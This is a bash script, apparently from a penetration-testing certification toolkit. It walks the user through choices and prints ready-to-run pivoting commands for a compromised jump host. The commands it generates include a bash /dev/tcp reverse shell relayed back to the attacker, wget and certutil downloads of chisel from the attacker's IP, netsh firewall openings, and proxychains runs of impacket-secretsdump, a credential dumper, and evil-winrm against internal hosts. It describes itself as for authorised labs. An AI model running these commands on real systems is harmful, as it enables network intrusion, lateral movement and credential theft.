#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Port Forward Auto-Wizard
#
# Usage (interactive):
#   ./port_forward_auto.sh
#
# Generates the exact forwarding command for your scenario.
# Supports: SSH -L/-R/-D, Chisel, Socat, Netsh, Datapipe
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║           PORT FORWARD & PIVOT AUTO-WIZARD              ║"
echo "║      Generates exact commands for your scenario          ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"

# ─────────────────────────────────────────────
# Quick Reference Mode (no args = interactive)
# ─────────────────────────────────────────────
if [[ "${1:-}" == "ref" ]]; then
    echo -e "${CYAN}=== QUICK REFERENCE ===${NC}"
    echo
    cat << 'REFBLOCK'
╔══════════════════════════════════════════════════════════════════════╗
║                 PORT FORWARDING QUICK REFERENCE                       ║
╠══════════════════╦══════════════════════════════════════════════════╣
║ SSH -L (Local)   ║ Kali port → Target internal service               ║
║                  ║ ssh -L <LPORT>:<TARGET_INT_IP>:<TARGET_INT_PORT> user@JUMP  ║
╠══════════════════╬══════════════════════════════════════════════════╣
║ SSH -R (Remote)  ║ Bring shell from target back to Kali port         ║
║                  ║ (On Target) ssh -R <RPORT>:127.0.0.1:22 kali@KALI_IP  ║
╠══════════════════╬══════════════════════════════════════════════════╣
║ SSH -D (Dynamic) ║ SOCKS5 proxy through SSH jump host                ║
║                  ║ ssh -D 1080 -N user@JUMP_IP                       ║
╠══════════════════╬══════════════════════════════════════════════════╣
║ Chisel Reverse   ║ Best for no SSH access. Reverse SOCKS tunnel.     ║
║ SOCKS            ║ Kali: chisel server -p 8000 --reverse             ║
║                  ║ Target: chisel client KALI_IP:8000 R:1080:socks   ║
╠══════════════════╬══════════════════════════════════════════════════╣
║ Socat Local Fwd  ║ Forward single port on Linux target               ║
║                  ║ socat TCP-LISTEN:8080,fork TCP:INTERNAL:80        ║
╠══════════════════╬══════════════════════════════════════════════════╣
║ Netsh (Windows)  ║ Port forward on Windows target                    ║
║                  ║ netsh interface portproxy add v4tov4 ...          ║
╚══════════════════╩══════════════════════════════════════════════════╝

ProxyChains (scan through SOCKS):
  proxychains4 nmap -sT -Pn -p 80,445,3389 172.16.x.x
  proxychains4 evil-winrm -i 172.16.x.x -u admin -p 'pass'
  proxychains4 impacket-secretsdump domain/user:pass@172.16.x.x
REFBLOCK
    exit 0
fi

# ─────────────────────────────────────────────
# Interactive Wizard
# ─────────────────────────────────────────────

read -rp "$(echo -e "${BLUE}[?]${NC} Your Kali/Attacker IP (tun0): ")" KALI_IP
read -rp "$(echo -e "${BLUE}[?]${NC} Compromised/Jump Host IP: ")" JUMP_IP
read -rp "$(echo -e "${BLUE}[?]${NC} OS of Jump Host [linux/windows]: ")" JUMP_OS

echo
echo "What do you want to reach?"
echo "  1) A single port on an internal host (Local Port Forward)"
echo "  2) Create a full SOCKS proxy (Dynamic Tunnel / Chisel)"
echo "  3) Bring a reverse shell back through the pivot"
echo "  4) Forward RDP (3389) through the pivot"
read -rp "$(echo -e "${BLUE}[?]${NC} Choice [1-4]: ")" CHOICE

label

case "$CHOICE" in
    1)
        read -rp "$(echo -e "${BLUE}[?]${NC} Internal target IP (behind jump host): ")" INT_IP
        read -rp "$(echo -e "${BLUE}[?]${NC} Internal target port (e.g. 445, 80, 3306): ")" INT_PORT
        read -rp "$(echo -e "${BLUE}[?]${NC} Local port to listen on Kali (e.g. 4445): ")" LOCAL_PORT
        read -rp "$(echo -e "${BLUE}[?]${NC} SSH user on jump host: ")" SSH_USER

        echo
        ok "=== SSH LOCAL PORT FORWARD ==="
        echo "  ssh -L ${LOCAL_PORT}:${INT_IP}:${INT_PORT} ${SSH_USER}@${JUMP_IP} -N -f"
        echo
        ok "=== Then access the internal service on Kali: ==="
        echo "  # Port ${INT_PORT} on internal ${INT_IP} is now at localhost:${LOCAL_PORT}"
        echo "  curl http://localhost:${LOCAL_PORT}/"
        echo "  smbclient //localhost/share -p ${LOCAL_PORT}"
        echo
        if [[ "${JUMP_OS,,}" == "linux" ]]; then
            ok "=== Alternative: Socat on jump host ==="
            echo "  (On ${JUMP_IP}) socat TCP-LISTEN:${LOCAL_PORT},fork TCP:${INT_IP}:${INT_PORT} &"
            echo "  Then connect from Kali to ${JUMP_IP}:${LOCAL_PORT}"
        else
            ok "=== Alternative: Netsh on Windows jump host ==="
            echo "  (On ${JUMP_IP} cmd.exe as admin):"
            echo "  netsh interface portproxy add v4tov4 listenport=${LOCAL_PORT} listenaddress=0.0.0.0 connectport=${INT_PORT} connectaddress=${INT_IP}"
            echo "  netsh advfirewall firewall add rule name='PivotFwd' dir=in action=allow protocol=TCP localport=${LOCAL_PORT}"
        fi
        ;;

    2)
        echo
        echo "SOCKS proxy type:"
        echo "  1) SSH Dynamic (-D) - requires SSH access to jump host"
        echo "  2) Chisel Reverse SOCKS - works without SSH, over HTTP"
        read -rp "$(echo -e "${BLUE}[?]${NC} Choice [1-2]: ")" SOCKS_CHOICE

        read -rp "$(echo -e "${BLUE}[?]${NC} SOCKS proxy port on Kali (default: 1080): ")" SOCKS_PORT
        SOCKS_PORT="${SOCKS_PORT:-1080}"

        echo
        if [[ "$SOCKS_CHOICE" == "1" ]]; then
            read -rp "$(echo -e "${BLUE}[?]${NC} SSH user on jump host: ")" SSH_USER
            ok "=== SSH DYNAMIC SOCKS PROXY ==="
            echo "  ssh -D ${SOCKS_PORT} -N -f ${SSH_USER}@${JUMP_IP}"
            echo
            ok "=== proxychains config (add to /etc/proxychains4.conf): ==="
            echo "  socks5 127.0.0.1 ${SOCKS_PORT}"
            echo
            ok "=== Scan internal network via SOCKS: ==="
            echo "  proxychains4 -q nmap -sT -Pn -p 22,80,445,3389 <INTERNAL_SUBNET>/24"
        else
            read -rp "$(echo -e "${BLUE}[?]${NC} Chisel server port on Kali (default: 8000): ")" CHISEL_PORT
            CHISEL_PORT="${CHISEL_PORT:-8000}"
            ok "=== CHISEL REVERSE SOCKS ==="
            echo "  [Step 1 on Kali]: chisel server -p ${CHISEL_PORT} --reverse"
            echo
            echo "  [Step 2 on ${JUMP_IP}]:"
            if [[ "${JUMP_OS,,}" == "linux" ]]; then
                echo "  ./chisel client ${KALI_IP}:${CHISEL_PORT} R:${SOCKS_PORT}:socks"
            else
                echo "  .\\chisel.exe client ${KALI_IP}:${CHISEL_PORT} R:${SOCKS_PORT}:socks"
            fi
            echo
            ok "=== proxychains config: ==="
            echo "  socks5 127.0.0.1 ${SOCKS_PORT}"
            echo
            ok "=== Transfer Chisel to target: ==="
            echo "  # Linux: wget http://${KALI_IP}:8080/chisel -O /tmp/chisel && chmod +x /tmp/chisel"
            echo "  # Windows: certutil -urlcache -split -f http://${KALI_IP}:8080/chisel.exe C:\\Temp\\chisel.exe"
        fi
        ;;

    3)
        read -rp "$(echo -e "${BLUE}[?]${NC} Reverse shell listener port on Kali: ")" SHELL_PORT
        echo
        ok "=== DOUBLE PIVOT - REVERSE SHELL BACK TO KALI ==="
        echo "  # On Kali (start listener):"
        echo "  nc -lvnp ${SHELL_PORT}"
        echo
        echo "  # On internal target, send shell to jump host first:"
        echo "  bash -c 'bash -i >& /dev/tcp/${JUMP_IP}/${SHELL_PORT} 0>&1'"
        echo
        echo "  # On jump host (relay the shell back to Kali):"
        if [[ "${JUMP_OS,,}" == "linux" ]]; then
            echo "  socat TCP-LISTEN:${SHELL_PORT},fork TCP:${KALI_IP}:${SHELL_PORT} &"
        else
            echo "  # Windows: use chisel or plink:"
            echo "  plink.exe -R ${SHELL_PORT}:localhost:${SHELL_PORT} kali@${KALI_IP}"
        fi
        ;;

    4)
        read -rp "$(echo -e "${BLUE}[?]${NC} Internal Windows target IP: ")" RDP_TARGET
        read -rp "$(echo -e "${BLUE}[?]${NC} Local RDP port on Kali (default: 13389): ")" RDP_LOCAL
        RDP_LOCAL="${RDP_LOCAL:-13389}"
        read -rp "$(echo -e "${BLUE}[?]${NC} SSH user on jump host: ")" SSH_USER

        echo
        ok "=== RDP PORT FORWARD THROUGH SSH ==="
        echo "  ssh -L ${RDP_LOCAL}:${RDP_TARGET}:3389 ${SSH_USER}@${JUMP_IP} -N -f"
        echo
        ok "=== Connect to RDP from Kali: ==="
        echo "  xfreerdp /v:localhost:${RDP_LOCAL} /u:Administrator /p:'password' /dynamic-resolution +clipboard"
        echo "  rdesktop -u Administrator -p password localhost:${RDP_LOCAL}"
        ;;

    *)
        warn "Invalid choice."
        exit 1
        ;;
esac

label
echo
ok "Add this line to /etc/proxychains4.conf if using SOCKS:"
echo -e "  ${YELLOW}socks5 127.0.0.1 <SOCKS_PORT>${NC}"
echo
ok "Reference all pivot techniques: ./modules/pivoting/pivot_helper.sh"
ok "For reference mode: $0 ref"
